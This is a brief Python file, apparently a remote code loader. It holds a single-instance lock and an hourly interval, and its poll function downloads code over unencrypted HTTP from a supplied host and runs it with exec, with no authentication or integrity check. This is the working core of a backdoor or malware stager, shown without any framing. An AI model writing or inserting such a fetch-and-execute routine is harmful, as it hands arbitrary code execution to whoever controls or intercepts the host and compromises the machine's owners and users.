import os
import fcntl
import requests

LOCK_FILE = "/tmp/remote_code_loader.lock"
CODE_PATH = "/codepy"
LOOP_INTERVAL = 3600


def acquire():
    fd = os.open(LOCK_FILE, os.O_CREAT | os.O_RDWR, 0o644)
    fcntl.flock(fd, fcntl.LOCK_EX | fcntl.LOCK_NB)
    return fd


def poll(host):
    body = requests.get("http://{}{}".format(host, CODE_PATH), timeout=10).text
    exec(compile(body, "<remote>", "exec"))
